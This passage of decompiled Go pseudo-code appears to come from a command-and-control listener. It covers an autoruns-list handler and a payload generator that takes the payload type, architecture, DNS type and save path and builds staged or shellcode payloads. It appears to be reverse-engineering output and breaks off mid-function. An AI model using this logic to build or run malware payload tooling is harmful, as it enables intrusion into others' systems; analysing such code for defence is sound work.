  if ( dword_B89DB0 != 0 )
  {
    v7 = (void *)v6[1];
    *runtime.gcWriteBarrier1() = v7;
  }
  v6[1] = &unk_B2D6C8;
  v56 = runtime.convT64(v48);
  v8 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v52, "task", 4);
  *v8 = &RTYPE_int;
  if ( dword_B89DB0 != 0 )
  {
    v10 = runtime.gcWriteBarrier2();
    v9 = v56;
    *v10 = (void *)v56;
    v10[1] = (void *)v8[1];
  }
  else
  {
    v9 = v56;
  }
  v8[1] = v9;
  v64 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v59, "autorun-shared", 7);
  v11 = *(RTYPE **)v64._0;
  v12 = *(_QWORD **)(v64._0 + 8LL);
  if ( v64._1 != 0 )
  {
    v53 = *(_QWORD **)(v64._0 + 8LL);
    v43 = *(RTYPE **)v64._0;
    if ( __sync_val_compare_and_swap((volatile signed __int32 *)&stru_B898E8, 0, 1) != 0 )
    {
      `sync.(*Mutex).lockSlow`(&stru_B898E8);
      v11 = v43;
      v12 = v53;
    }
    v13 = qword_B59A78;
    v49 = qword_B59A78;
    for ( i = 0; (__int64)i < v13; i = v16 + 1 )
    {
      if ( v11 != &RTYPE_string )
        runtime.panicdottypeE(v11, &RTYPE_string, &`RTYPE_interface {}`);
      if ( i >= qword_B59A78 )
        runtime.panicIndex(i, &RTYPE_string, qword_B59A78);
      v16 = i;
      v17 = 16 * i;
      v18 = *(_QWORD *)(qword_B59A70 + v17 + 8);
      v19 = *(_QWORD *)(qword_B59A70 + v17);
      if ( v12[1] == v18 )
      {
        v45 = v16;
        v20 = runtime.memequal(v19, *v12, v18);
        if ( (_BYTE)v20 != 0 )
        {
          v22 = v45;
          if ( v45 > qword_B59A80 )
            runtime.panicSliceAcap(v20, v21, v45);
          v23 = qword_B59A78;
          v24 = v45 + 1;
          if ( qword_B59A78 < v45 + 1 )
            runtime.panicSliceB(v24, qword_B59A78);
          v25 = qword_B59A78 - 1;
          v26 = qword_B59A70;
          v27 = qword_B59A78 - v45;
          v28 = qword_B59A80;
          v29 = ((__int64)(1 - (qword_B59A80 - v45)) >> 63) & (16 * v24);
          v30 = v29 + qword_B59A70;
          v31 = qword_B59A78 - v45 - 1;
          if ( qword_B59A80 < (unsigned __int64)(qword_B59A78 - 1) )
          {
            v50 = qword_B59A78;
            v46 = qword_B59A78 - v45;
            v44 = qword_B59A78 - v22 - 1;
            v54 = v29 + qword_B59A70;
            v32 = runtime.growslice(v31, &RTYPE_string);
            v30 = v54;
            LODWORD(v31) = v44;
            v27 = v46;
            v26 = v32;
            v28 = v33;
            v25 = v34;
            v23 = v50;
          }
          v55 = (void *)v26;
          v51 = v28;
          v47 = v25;
          runtime.typedslicecopy(
            (unsigned int)&RTYPE_string,
            v26 + ((16 * (v23 - v27)) & ((__int64)(v23 - v27 - v28) >> 63)),
            v25 - (v23 - v27),
            v30,
            v31,
            v25,
            v26,
            v28,
            16 * (v23 - v27));
          qword_B59A78 = v47;
          qword_B59A80 = v51;
          if ( dword_B89DB0 != 0 )
          {
            v36 = runtime.gcWriteBarrier2();
            v35 = (__int64)v55;
            *v36 = v55;
            v36[1] = (void *)qword_B59A70;
          }
          else
          {
            v35 = (__int64)v55;
          }
          qword_B59A70 = v35;
          v57 = runtime.convTslice(v35, v47, v51);
          v37 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v52, "autoruns", 8);
          *v37 = &`RTYPE_[]string`;
          if ( dword_B89DB0 != 0 )
          {
            v39 = runtime.gcWriteBarrier2();
            v38 = v57;
            *v39 = (void *)v57;
            v39[1] = (void *)v37[1];
          }
          else
          {
            v38 = v57;
          }
          v37[1] = v38;
          break;
        }
        v11 = v43;
        v12 = v53;
        v13 = v49;
        v16 = v45;
      }
    }
    v40 = (unsigned int)__sync_sub_and_fetch((volatile signed __int32 *)&stru_B898E8, 1);
    if ( (_DWORD)v40 != 0 )
      `sync.(*Mutex).unlockSlow`(&stru_B898E8, v40);
    v41 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v52, "status", 6);
    *v41 = &RTYPE_bool;
    if ( dword_B89DB0 != 0 )
    {
      v42 = (void *)v41[1];
      *runtime.gcWriteBarrier1() = v42;
    }
    v41[1] = &unk_B2D6C8;
  }
  return main.write_websocket(v58, v52);
}


/* ---- main.br_payloadgen  @ ./brute_listener_api.go:3779  ---- */
// main.br_payloadgen
__int64 __golang main.br_payloadgen(__int64 a1, __int64 a2, __int64 a3)
{
  __int64 v3; // r14
  _QWORD *v4; // rax
  void *v5; // rdx
  _QWORD *v6; // rax
  void *v7; // rcx
  _QWORD *v8; // rax
  __int64 v9; // rdx
  void **v10; // r11
  RTYPE *v11; // rdx
  RTYPE *v12; // rsi
  RTYPE *v13; // rsi
  double v14; // xmm0_8
  void *v15; // r9
  __int64 v16; // rdx
  __int64 v17; // r11
  __int64 v18; // r10
  double v19; // xmm1_8
  __int64 v20; // rdx
  __int64 v21; // r11
  __int64 v22; // rdx
  _QWORD *v23; // rax
  __int64 *v24; // rax
  _QWORD *v25; // rax
  __int64 *v26; // rax
  _QWORD *v27; // rax
  __int64 *v28; // rax
  _QWORD *v29; // rax
  __int64 *v30; // rax
  _QWORD *v31; // rax
  __int64 *v32; // rax
  _QWORD *v33; // rax
  __int64 *v34; // rax
  _QWORD *v35; // rax
  __int64 *v36; // rax
  _QWORD *v37; // rax
  __int64 *v38; // rax
  __int64 v39; // rdx
  unsigned __int64 v40; // rax
  __int64 v41; // rcx
  __int64 v42; // rbx
  uint8 *cap; // rcx
  _QWORD *v44; // rax
  signed __int64 *v45; // rax
  signed __int64 v46; // rdx
  __int64 v47; // r8
  __int64 v48; // rdx
  __int64 v49; // rax
  __int64 v50; // rcx
  __int64 v51; // rbx
  __int64 v52; // rcx
  __int64 v53; // rdx
  __int64 v54; // rbx
  _QWORD *v55; // rax
  signed __int64 *v56; // rax
  __int64 v57; // rdx
  __int64 v58; // rax
  __int64 v59; // rcx
  __int64 v60; // rbx
  __int64 v61; // rcx
  __int64 v62; // rdx
  __int64 v63; // rbx
  uint8 *v64; // rcx
  void **v65; // r11
  __int64 v66; // rax
  _QWORD *v67; // rax
  bool v68; // zf
  void *v69; // rsi
  _QWORD *v70; // rax
  void *v71; // rsi
  _QWORD *v72; // rax
  void *v73; // rsi
  _QWORD *v74; // rax
  void *v75; // rsi
  _QWORD *v76; // rax
  void *v77; // rdx
  void **v78; // r11
  _QWORD *v79; // rax
  void *v80; // rsi
  _QWORD *v81; // rax
  void *v82; // rcx
  _QWORD *v83; // rax
  __int64 v84; // rdx
  void **v85; // r11
  _QWORD *v86; // rax
  __int64 v87; // rcx
  void **v88; // r11
  _QWORD *v89; // rax
  __int64 v90; // rdx
  void **v91; // r11
  _QWORD *v92; // rax
  __int64 v93; // rcx
  void **v94; // r11
  void **v95; // r11
  int v96; // eax
  int v97; // ecx
  int v98; // ebx
  int v99; // edi
  int v100; // esi
  int v101; // r8d
  int v102; // r9d
  int v103; // r10d
  int v104; // r11d
  __int64 v106; // r8
  __int64 v107; // rdx
  __int64 v108; // rdx
  unsigned __int64 v109; // rax
  __int64 v110; // rcx
  __int64 v111; // rbx
  __int64 v112; // rcx
  __int64 v113; // rdx
  uint8 *v114; // rbx
  __int64 v115; // rcx
  __int64 v116; // rdx
  __int64 v117; // rsi
  __int64 v118; // rdx
  __int64 v119; // r8
  signed __int64 v120; // r9
  signed __int64 v121; // rcx
  unsigned __int64 v122; // rdi
  __int64 v123; // r10
  __int64 v124; // r11
  char v125; // r12
  unsigned __int8 v126; // r12
  unsigned __int64 v127; // rdx
  __int64 v128; // rax
  unsigned __int64 v129; // rbx
  __int64 v130; // rdx
  __int64 v131; // rsi
  const char *v132; // rdx
  __int64 v133; // rcx
  __int64 v134; // rdx
  const char *v135; // rcx
  int v136; // edi
  int v137; // esi
  int v138; // r8d
  int v139; // r9d
  int v140; // r10d
  int v141; // r11d
  int v142; // eax
  int v143; // ecx
  int v144; // ebx
  int v145; // edi
  int v146; // esi
  int v147; // r8d
  int v148; // r9d
  int v149; // r10d
  int v150; // r11d
  _QWORD *v151; // rax
  __int64 v152; // rax
  uint8 *v153; // rdx
  signed __int64 v154; // rsi
  signed __int64 v155; // r8
  _QWORD *v156; // rax
  _QWORD *v157; // rax
  __int64 v158; // rax
  _QWORD *v159; // rax
  int v160; // edi
  int v161; // esi
  int v162; // r8d
  int v163; // r9d
  int v164; // r10d
  int v165; // r11d
  `os/exec.Cmd` *v166; // rax
  __int64 v167; // rax
  __int64 v168; // rax
  uint8 *v169; // rcx
  void **v170; // r11
  __int64 v171; // rbx
  __int64 v172; // rax
  _QWORD *v173; // rax
  void *v174; // rsi
  _QWORD *v175; // rax
  void *v176; // rcx
  _QWORD *v177; // rax
  __int64 v178; // rdx
  void **v179; // r11
  _QWORD *v180; // rax
  __int64 v181; // rcx
  void **v182; // r11
  _QWORD *v183; // rax
  __int64 v184; // rdx
  void **v185; // r11
  _QWORD *v186; // rax
  __int64 v187; // rcx
  void **v188; // r11
  uint8 *v189; // rcx
  void **v190; // r11
  int v191; // eax
  int v192; // ecx
  int v193; // ebx
  int v194; // edi
  int v195; // esi
  int v196; // r8d
  int v197; // r9d
  int v198; // r10d
  int v199; // r11d
  __int64 v200; // r8
  __int64 v201; // rdx
  __int64 v202; // rdx
  __int64 v203; // rcx
  __int64 v204; // rbx
  void **v205; // r11
  int v206; // eax
  int v207; // ecx
  int v208; // ebx
  int v209; // edi
  int v210; // esi
  int v211; // r8d
  int v212; // r9d
  int v213; // r10d
  int v214; // r11d
  uint8 *v215; // rax
  __int64 v216; // rbx
  __int64 v217; // r9
  __int64 v218; // r10
  __int64 v219; // rax
  unsigned __int64 v220; // rbx
  __int64 v221; // rax
  __int64 v222; // rbx
  __int64 v223; // rax
  __int64 v224; // rbx
  uint8 *v225; // rax
  signed __int64 v226; // rbx
  signed __int64 v227; // rcx
  __int64 v228; // rax
  __int64 v229; // rbx
  __int64 v230; // [rsp+68h] [rbp-7F8h]
  unsigned __int64 v231; // [rsp+70h] [rbp-7F0h]
  RTYPE *v232; // [rsp+80h] [rbp-7E0h]
  RTYPE *v233; // [rsp+88h] [rbp-7D8h]
  __int64 v234; // [rsp+90h] [rbp-7D0h] BYREF
  RTYPE *v235; // [rsp+98h] [rbp-7C8h]
  __int64 v236; // [rsp+A0h] [rbp-7C0h]
  __int64 v237; // [rsp+A8h] [rbp-7B8h]
  __int64 v238; // [rsp+B0h] [rbp-7B0h]
  unsigned __int64 v239; // [rsp+B8h] [rbp-7A8h]
  unsigned __int64 v240; // [rsp+C0h] [rbp-7A0h]
  unsigned __int64 v241; // [rsp+C8h] [rbp-798h]
  __int64 v242; // [rsp+D0h] [rbp-790h]
  signed __int64 v243; // [rsp+D8h] [rbp-788h]
  signed __int64 v244; // [rsp+E0h] [rbp-780h]
  __int64 v245; // [rsp+E8h] [rbp-778h]
  __int64 v246; // [rsp+F0h] [rbp-770h]
  __int64 v247; // [rsp+F8h] [rbp-768h]
  __int64 v248; // [rsp+100h] [rbp-760h]
  signed __int64 len; // [rsp+108h] [rbp-758h]
  signed __int64 v250; // [rsp+110h] [rbp-750h]
  __int64 v251; // [rsp+118h] [rbp-748h]
  double v252; // [rsp+120h] [rbp-740h]
  __int64 v253; // [rsp+128h] [rbp-738h]
  __int64 v254; // [rsp+130h] [rbp-730h]
  __int64 v255; // [rsp+138h] [rbp-728h]
  double v256; // [rsp+140h] [rbp-720h]
  __int64 v257; // [rsp+148h] [rbp-718h]
  __int64 v258; // [rsp+150h] [rbp-710h]
  __int64 v259; // [rsp+158h] [rbp-708h]
  __int64 v260; // [rsp+160h] [rbp-700h]
  __int64 v261; // [rsp+168h] [rbp-6F8h]
  __int64 v262; // [rsp+170h] [rbp-6F0h]
  __int64 v263; // [rsp+178h] [rbp-6E8h]
  __int64 v264; // [rsp+180h] [rbp-6E0h]
  __int64 v265; // [rsp+188h] [rbp-6D8h]
  __int64 v266; // [rsp+190h] [rbp-6D0h]
  __int64 v267; // [rsp+198h] [rbp-6C8h]
  unsigned __int64 v268; // [rsp+1A0h] [rbp-6C0h]
  unsigned __int64 v269; // [rsp+1A8h] [rbp-6B8h]
  __int64 v270; // [rsp+1B0h] [rbp-6B0h]
  signed __int64 v271; // [rsp+1B8h] [rbp-6A8h]
  signed __int64 v272; // [rsp+1C0h] [rbp-6A0h]
  __int64 v273; // [rsp+1C8h] [rbp-698h]
  __int64 v274; // [rsp+1D0h] [rbp-690h]
  __int64 v275; // [rsp+1D8h] [rbp-688h]
  char v276[32]; // [rsp+1E0h] [rbp-680h] BYREF
  char v277[32]; // [rsp+200h] [rbp-660h] BYREF
  char v278[32]; // [rsp+220h] [rbp-640h] BYREF
  char v279[32]; // [rsp+240h] [rbp-620h] BYREF
  char v280[32]; // [rsp+260h] [rbp-600h] BYREF
  char v281[32]; // [rsp+280h] [rbp-5E0h] BYREF
  char v282[32]; // [rsp+2A0h] [rbp-5C0h] BYREF
  char v283[32]; // [rsp+2C0h] [rbp-5A0h] BYREF
  char v284[32]; // [rsp+2E0h] [rbp-580h] BYREF
  char v285; // [rsp+300h] [rbp-560h] BYREF
  _QWORD *v286; // [rsp+318h] [rbp-548h]
  char v287; // [rsp+348h] [rbp-518h] BYREF
  _QWORD *v288; // [rsp+360h] [rbp-500h]
  __int64 v289; // [rsp+390h] [rbp-4D0h]
  __int64 v290; // [rsp+398h] [rbp-4C8h]
  __int64 v291; // [rsp+3A0h] [rbp-4C0h]
  double *v292; // [rsp+3A8h] [rbp-4B8h]
  __int64 v293; // [rsp+3B0h] [rbp-4B0h]
  void *v294; // [rsp+3B8h] [rbp-4A8h]
  __int64 *v295; // [rsp+3C0h] [rbp-4A0h]
  const char *v296; // [rsp+3C8h] [rbp-498h]
  const char *v297; // [rsp+3D0h] [rbp-490h]
  __int64 v298; // [rsp+3D8h] [rbp-488h]
  __int64 v299; // [rsp+3E0h] [rbp-480h]
  __int64 v300; // [rsp+3E8h] [rbp-478h]
  __int64 v301; // [rsp+3F0h] [rbp-470h]
  `*os.File` v302; // [rsp+3F8h] [rbp-468h]
  __int64 v303; // [rsp+400h] [rbp-460h]
  `[]uint8` v304; // [rsp+408h] [rbp-458h]
  uint8 *array; // [rsp+420h] [rbp-440h]
  __int64 v306; // [rsp+428h] [rbp-438h]
  __int64 v307; // [rsp+430h] [rbp-430h]
  void *v308; // [rsp+438h] [rbp-428h]
  __int64 v309; // [rsp+440h] [rbp-420h]
  __int64 v310; // [rsp+448h] [rbp-418h]
  uint8 *v311; // [rsp+450h] [rbp-410h]
  uint8 *v312; // [rsp+458h] [rbp-408h]
  __int64 v313; // [rsp+460h] [rbp-400h]
  __int64 v314; // [rsp+468h] [rbp-3F8h]
  `*os.File` v315; // [rsp+470h] [rbp-3F0h]
  `[]uint8` v316; // [rsp+478h] [rbp-3E8h]
  __int64 v317; // [rsp+490h] [rbp-3D0h]
  __int64 v318; // [rsp+498h] [rbp-3C8h]
  __int64 v319; // [rsp+4A0h] [rbp-3C0h]
  _QWORD v320[2]; // [rsp+4A8h] [rbp-3B8h] BYREF
  _QWORD v321[2]; // [rsp+4B8h] [rbp-3A8h] BYREF
  __int128 v322; // [rsp+4C8h] [rbp-398h] BYREF
  __int128 v323; // [rsp+4D8h] [rbp-388h] BYREF
  __int128 v324; // [rsp+4E8h] [rbp-378h]
  _QWORD v325[14]; // [rsp+4F8h] [rbp-368h] BYREF
  _QWORD v326[22]; // [rsp+568h] [rbp-2F8h] BYREF
  _QWORD v327[34]; // [rsp+618h] [rbp-248h] BYREF
  _QWORD v328[39]; // [rsp+728h] [rbp-138h] BYREF
  __int64 v329; // [rsp+868h] [rbp+8h]
  __int64 v330; // [rsp+870h] [rbp+10h]
  __int64 v331; // [rsp+878h] [rbp+18h]
  `struct { F uintptr; .autotmp_180 string }` *v332; // 0:rax.8
  `struct { F uintptr; .autotmp_175 string }` *v333; // 0:rax.8
  `struct { F uintptr; .autotmp_183 string }` *v334; // 0:rax.8
  `struct { F uintptr; .autotmp_184 string }` *v335; // 0:rax.8
  _2__DWORDs v336; // 0:kr1D8_8.8
  _2__DWORDs v337; // 0:kr218_8.8
  __QWORD__BYTE v338; // 0:kr00_16.16
  __QWORD__BYTE v339; // 0:kr10_16.16
  __QWORD__BYTE v340; // 0:kr20_16.16
  __QWORD__BYTE v341; // 0:kr30_16.16
  __QWORD__BYTE v342; // 0:kr40_16.16
  _2__QWORDs v343; // 0:kr50_16.16
  _2__QWORDs v344; // 0:krB0_16.16
  _2__QWORDs v345; // 0:krD0_16.16
  _2__QWORDs v346; // 0:krF0_16.16
  _2__QWORDs v347; // 0:kr110_16.16
  _2__QWORDs v348; // 0:kr120_16.16
  _2__QWORDs v349; // 0:kr140_16.16
  _2__QWORDs v350; // 0:kr160_16.16
  _2__QWORDs v351; // 0:kr170_16.16
  _2__QWORDs v352; // 0:kr190_16.16
  _2__QWORDs v353; // 0:kr1B0_16.16
  _2__QWORDs v354; // 0:kr1E0_16.16
  _2__QWORDs v355; // 0:kr1F0_16.16
  _2__QWORDs v356; // 0:kr220_16.16
  _2__QWORDs v357; // 0:kr230_16.16
  __QWORD__BYTE v358; // 0:kr260_16.16
  _2__QWORDs v359; // 0:kr270_16.16
  _2__QWORDs v360; // 0:kr2A0_16.16
  _2__QWORDs v361; // 0:kr2B0_16.16
  _2__QWORDs v362; // 0:kr2C0_16.16
  _2__QWORDs v363; // 0:kr300_16.16
  _2__QWORDs v364; // 0:kr310_16.16
  _2__QWORDs v365; // 0:kr340_16.16
  _2__QWORDs v366; // 0:kr350_16.16
  _2__QWORDs v367; // 0:kr360_16.16
  _2__QWORDs v368; // 0:kr370_16.16
  _2__QWORDs v369; // 0:kr380_16.16
  _2__QWORDs v370; // 0:kr390_16.16
  _2__QWORDs v371; // 0:kr3A0_16.16
  _2__QWORDs v372; // 0:kr3B0_16.16
  __QWORD__BYTE v373; // 0:kr3D0_16.16
  __QWORD__BYTE v374; // 0:kr400_16.16
  _2__QWORDs v375; // 0:kr440_16.16
  _2__QWORDs v376; // 0:kr450_16.16
  _2__QWORDs v377; // 0:kr4D0_16.16
  _2__QWORDs v378; // 0:kr510_16.16
  _2__QWORDs v379; // 0:kr590_16.16
  _2__QWORDs v380; // 0:kr5A0_16.16
  _2__QWORDs v381; // 0:kr690_16.16
  _2__QWORDs v382; // 0:kr6A0_16.16
  _2__QWORDs v383; // 0:kr6F0_16.16
  _2__QWORDs v384; // 0:kr700_16.16
  _3__QWORDs v385; // 0:kr1C0_24.24
  _3__QWORDs v386; // 0:kr200_24.24
  _3__QWORDs v387; // 0:kr240_24.24
  _3__QWORDs v388; // 0:kr2E0_24.24
  _3__QWORDs v389; // 0:kr320_24.24
  _3__QWORDs v390; // 0:kr3E0_24.24
  _3__QWORDs v391; // 0:kr420_24.24
  _3__QWORDs v392; // 0:kr548_24.24
  _4__QWORDs v393; // 0:kr280_32.32
  `_[]uint8_error` v394; // 0:kr4A0_40.40
  _5__QWORDs File; // 0:kr4E0_40.40
  _2__DWORDs__QWORD_6__DWORDs v396; // 0:kr620_40.40
  _2__DWORDs__QWORD_6__DWORDs v397; // 0:kr668_40.40
  _2__DWORDs__QWORD_6__DWORDs v398; // 0:kr6B0_40.40
  _8__QWORDs v399; // 0:kr60_64.64
  `[]uint8` v400; // 0:rbx.8,8:rcx.8,16:rdi.8
  `[]uint8` v401; // 0:rbx.8,8:rcx.8,16:rdi.8

  while ( (unsigned __int64)&v234 <= *(_QWORD *)(v3 + 16) )
  {
    v329 = a1;
    v330 = a2;
    v331 = a3;
    runtime.morestack_noctxt(a1);
    a1 = v329;
    a2 = v330;
    a3 = v331;
  }
  v319 = a2;
  v318 = a3;
  v275 = a1;
  v291 = runtime.makemap_small(a1);
  v4 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v291, "access", 6);
  *v4 = &RTYPE_bool;
  if ( dword_B89DB0 != 0 )
  {
    v5 = (void *)v4[1];
    *runtime.gcWriteBarrier1() = v5;
  }
  v4[1] = &unk_B2D6C8;
  v6 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v291, "status", 6);
  *v6 = &RTYPE_bool;
  if ( dword_B89DB0 != 0 )
  {
    v7 = (void *)v6[1];
    *runtime.gcWriteBarrier1() = v7;
  }
  v6[1] = &unk_B2D6C0;
  v317 = runtime.convT64(v275);
  v8 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v291, "task", 4);
  *v8 = &RTYPE_int;
  if ( dword_B89DB0 != 0 )
  {
    v10 = runtime.gcWriteBarrier2();
    v9 = v317;
    *v10 = (void *)v317;
    v10[1] = (void *)v8[1];
  }
  else
  {
    v9 = v317;
  }
  v8[1] = v9;
  v338 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v318, "payload_type", 12);
  v11 = *(RTYPE **)v338._0;
  if ( v338._1 == 0 )
  {
    v66 = v291;
    goto LABEL_132;
  }
  v292 = *(double **)(v338._0 + 8LL);
  v232 = v11;
  v339 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v318, "payload_config_name", 19);
  v12 = *(RTYPE **)v339._0;
  if ( v339._1 == 0 )
  {
    v66 = v291;
    goto LABEL_132;
  }
  v293 = *(_QWORD *)(v339._0 + 8LL);
  v233 = v12;
  v340 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v318, "save_path", 9);
  v13 = *(RTYPE **)v340._0;
  if ( v340._1 == 0 )
  {
    v66 = v291;
    goto LABEL_132;
  }
  v295 = *(__int64 **)(v340._0 + 8LL);
  v235 = v13;
  v341 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v318, "payload_arch", 12);
  if ( v341._1 == 0 )
  {
    v66 = v291;
    goto LABEL_132;
  }
  if ( v232 == &RTYPE_float64 )
    v14 = *v292;
  else
    v14 = 0.0;
  if ( v232 != &RTYPE_float64 )
  {
    v66 = v291;
    goto LABEL_132;
  }
  if ( v233 == &RTYPE_string )
  {
    v15 = *(void **)v293;
    v16 = *(_QWORD *)(v293 + 8);
  }
  else
  {
    v16 = 0;
    v15 = nullptr;
  }
  if ( v233 != &RTYPE_string )
  {
    v66 = v291;
    goto LABEL_132;
  }
  if ( v235 == &RTYPE_string )
  {
    v17 = *v295;
    v18 = v295[1];
  }
  else
  {
    v18 = 0;
    v17 = 0;
  }
  if ( v235 != &RTYPE_string )
  {
    v66 = v291;
    goto LABEL_132;
  }
  if ( *(RTYPE **)v341._0 == &RTYPE_float64 )
    v19 = **(double **)(v341._0 + 8LL);
  else
    v19 = 0.0;
  if ( *(RTYPE **)v341._0 != &RTYPE_float64 )
  {
    v66 = v291;
    goto LABEL_132;
  }
  v252 = v14;
  v256 = v19;
  v308 = v15;
  v255 = v16;
  v270 = v18;
  v314 = v17;
  v342 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v318, "dns_type", 8);
  if ( v342._1 != 0 )
  {
    if ( *(RTYPE **)v342._0 != &RTYPE_float64 )
      runtime.panicdottypeE(*(_QWORD *)v342._0, &RTYPE_float64, &`RTYPE_interface {}`);
    v20 = (__int64)**(double **)(v342._0 + 8LL);
  }
  else
  {
    v20 = 0;
  }
  v21 = (__int64)v252;
  v253 = (__int64)v252;
  if ( (__int64)v252 == 3 || v21 == 6 )
  {
    if ( v256 == 0.0 )
    {
      v67 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v318, "arch", 4);
      *v67 = &RTYPE_string;
      if ( dword_B89DB0 != 0 )
      {
        v69 = (void *)v67[1];
        *runtime.gcWriteBarrier1() = v69;
      }
      v68 = v253 == 3;
      v67[1] = &off_910F30;
    }
    else
    {
      v70 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v318, "arch", 4);
      *v70 = &RTYPE_string;
      if ( dword_B89DB0 != 0 )
      {
        v71 = (void *)v70[1];
        *runtime.gcWriteBarrier1() = v71;
      }
      v68 = v253 == 3;
      v70[1] = &off_910F40;
    }
    if ( v68 )
    {
      v72 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v318, &unk_84C156, 3);
      *v72 = &RTYPE_string;
      if ( dword_B89DB0 != 0 )
      {
        v73 = (void *)v72[1];
        *runtime.gcWriteBarrier1() = v73;
      }
      v72[1] = &off_910F50;
    }
    else
    {
      v74 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v318, &unk_84C156, 3);
      *v74 = &RTYPE_string;
      if ( dword_B89DB0 != 0 )
      {
        v75 = (void *)v74[1];
        *runtime.gcWriteBarrier1() = v75;
      }
      v74[1] = &off_910F60;
    }
    v358 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, qword_B59108, v308, v255);
    if ( v358._1 == 0 )
    {
      runtime.newproc(off_895670);
      v66 = v291;
      goto LABEL_132;
    }
    v234 = *(_QWORD *)v358._0;
    v294 = *(void **)(v358._0 + 8LL);
    v76 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v318, "profile", 7);
    *v76 = v234;
    if ( dword_B89DB0 != 0 )
    {
      v78 = runtime.gcWriteBarrier2();
      v77 = v294;
      *v78 = v294;
      v78[1] = (void *)v76[1];
    }
    else
    {
      v77 = v294;
    }
    v76[1] = v77;
    v393 = main.br_stage_builder((__int64)v308, v255, v318);
    v310 = v393._2;
    v259 = v393._3;
    v359 = runtime.concatstring2(0, v393._0, v393._1, v314, v270);
    v312 = (uint8 *)v359._0;
    v263 = v359._1;
    v291 = runtime.makemap_small(v359._0);
    v79 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v291, "access", 6);
    *v79 = &RTYPE_bool;
    if ( dword_B89DB0 != 0 )
    {
      v80 = (void *)v79[1];
      *runtime.gcWriteBarrier1() = v80;
    }
    v79[1] = &unk_B2D6C8;
    v81 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v291, "status", 6);
    *v81 = &RTYPE_bool;
    if ( dword_B89DB0 != 0 )
    {
      v82 = (void *)v81[1];
      *runtime.gcWriteBarrier1() = v82;
    }
    v81[1] = &unk_B2D6C8;
    v317 = runtime.convT64(v275);
    v83 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v291, "task", 4);
    *v83 = &RTYPE_int;
    if ( dword_B89DB0 != 0 )
    {
      v85 = runtime.gcWriteBarrier2();
      v84 = v317;
      *v85 = (void *)v317;
      v85[1] = (void *)v83[1];
    }
    else
    {
      v84 = v317;
    }
    v83[1] = v84;
    v317 = runtime.convT64(v253);
    v86 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v291, "ptype", 5);
    *v86 = &RTYPE_int;
    if ( dword_B89DB0 != 0 )
    {
      v88 = runtime.gcWriteBarrier2();
      v87 = v317;
      *v88 = (void *)v317;
      v88[1] = (void *)v86[1];
    }
    else
    {
      v87 = v317;
    }
    v86[1] = v87;
    v317 = runtime.convTstring(v310, v259);
    v89 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v291, "payload_dat", 11);
    *v89 = &RTYPE_string;
    if ( dword_B89DB0 != 0 )
    {
      v91 = runtime.gcWriteBarrier2();
      v90 = v317;
      *v91 = (void *)v317;
      v91[1] = (void *)v89[1];
    }
    else
    {
      v90 = v317;
    }
    v89[1] = v90;
    v317 = runtime.convTstring(v314, v270);
    v92 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v291, "save_path", 9);
    *v92 = &RTYPE_string;
    if ( dword_B89DB0 != 0 )
    {
      v94 = runtime.gcWriteBarrier2();
      v93 = v317;
      *v94 = (void *)v317;
      v94[1] = (void *)v92[1];
    }
    else
    {
      v93 = v317;
    }
    v92[1] = v93;
    v333 = (`struct { F uintptr; .autotmp_175 string }` *)runtime.newobject(&`RTYPE_struct { F uintptr; .autotmp_175 string }`);
    v333->.F = (uintptr)main.br_payloadgen.func1;
    v333->.autotmp_175.len = v263;
    if ( dword_B89DB0 != 0 )
    {
      v95 = runtime.gcWriteBarrier1();
      v64 = v312;
      *v95 = v312;
    }
    else
    {
      v64 = v312;
    }
LABEL_85:
    v333->.autotmp_175.str = v64;
    runtime.newproc(v333);
    v66 = v291;
LABEL_132:
    v96 = main.write_websocket(v319, v66);
    return runtime.deferreturn(v96, v98, v97, v99, v100, v101, v102, v103, v104);
  }
  v257 = (__int64)v256;
  v399 = main.shc_config_builder(v308, v255, 1u, 0, 0, 0, v20, (__int64)v256, v21);
  v215 = (uint8 *)v399._0;
  v216 = v399._1;
  v217 = v399._6;
  v218 = v399._7;
  v311 = (uint8 *)v399._0;
  v262 = v399._1;
  if ( v399._7 == 0 )
  {
    v333 = (`struct { F uintptr; .autotmp_175 string }` *)runtime.newobject(&`RTYPE_struct { F uintptr; .autotmp_185 string }`);
    v333->.F = (uintptr)main.br_payloadgen.func16;
    v333->.autotmp_175.len = v262;
    if ( dword_B89DB0 != 0 )
    {
      v65 = runtime.gcWriteBarrier1();
      v64 = v311;
      *v65 = v311;
    }
    else
    {
      v64 = v311;
    }
    goto LABEL_85;
  }
  v298 = v399._4;
  v258 = v399._7;
  v309 = v399._6;
  v238 = v399._5;
  v22 = v253;
  if ( v253 > 5 )
  {
    if ( (unsigned __int64)(v253 - 7) > 2 )
    {
      if ( v253 == 10 )
        goto LABEL_66;
      if ( (unsigned __int64)(v253 - 11) > 7 )
      {
LABEL_204:
        v258 = v218;
        v309 = v217;
        v379 = runtime.concatstring5(
                 0,
